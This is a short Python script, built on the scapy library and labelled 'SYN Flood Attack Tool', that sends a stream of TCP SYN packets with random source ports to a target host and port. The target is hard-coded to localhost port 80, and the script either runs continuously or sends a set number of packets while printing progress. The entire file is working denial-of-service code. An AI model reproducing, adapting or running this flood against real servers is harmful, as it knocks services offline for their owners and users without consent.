#!/usr/bin/env python3
from scapy.all import *
import random
import time
import sys

def send_syn_packet(target_ip, target_port):
    src_port = random.randint(1024, 65535)
    seq_num = random.randint(1000, 4294967295)
    ip_layer = IP(dst=target_ip)
    tcp_layer = TCP(sport=src_port, dport=target_port, flags="S", seq=seq_num)
    packet = ip_layer / tcp_layer
    send(packet, verbose=0)

def syn_flood(target_ip, target_port, count=None, delay=0.01):
    print("[+] SYN Flood Attack Tool")
    print("[+] Target: {}:{}".format(target_ip, target_port))
    packet_count = 0
    
    try:
        if count is None:
            print("[+] Continuous mode - Ctrl+C to stop")
            while True:
                send_syn_packet(target_ip, target_port)
                packet_count += 1
                if packet_count % 50 == 0:
                    print("[+] {} packets sent".format(packet_count))
                time.sleep(delay)
        else:
            print("[+] Sending {} packets...".format(count))
            for i in range(count):
                send_syn_packet(target_ip, target_port)
                packet_count += 1
                if (i + 1) % 50 == 0:
                    print("[+] Progress: {}/{}".format(i + 1, count))
                time.sleep(delay)
            print("[+] Done! Total: {}".format(packet_count))
            
    except KeyboardInterrupt:
        print("\n[!] Stopped")
    finally:
        print("[+] Total packets: {}".format(packet_count))

def main():
    TARGET_IP = "127.0.0.1"
    TARGET_PORT = 80
    
    if len(sys.argv) > 1:
        try:
            count = int(sys.argv[1])
            syn_flood(TARGET_IP, TARGET_PORT, count=count, delay=0.01)
        except ValueError:
            print("Usage: python3 synflood.py [packet_count]")
    else:
        syn_flood(TARGET_IP, TARGET_PORT, delay=0.01)

if __name__ == "__main__":
    main()
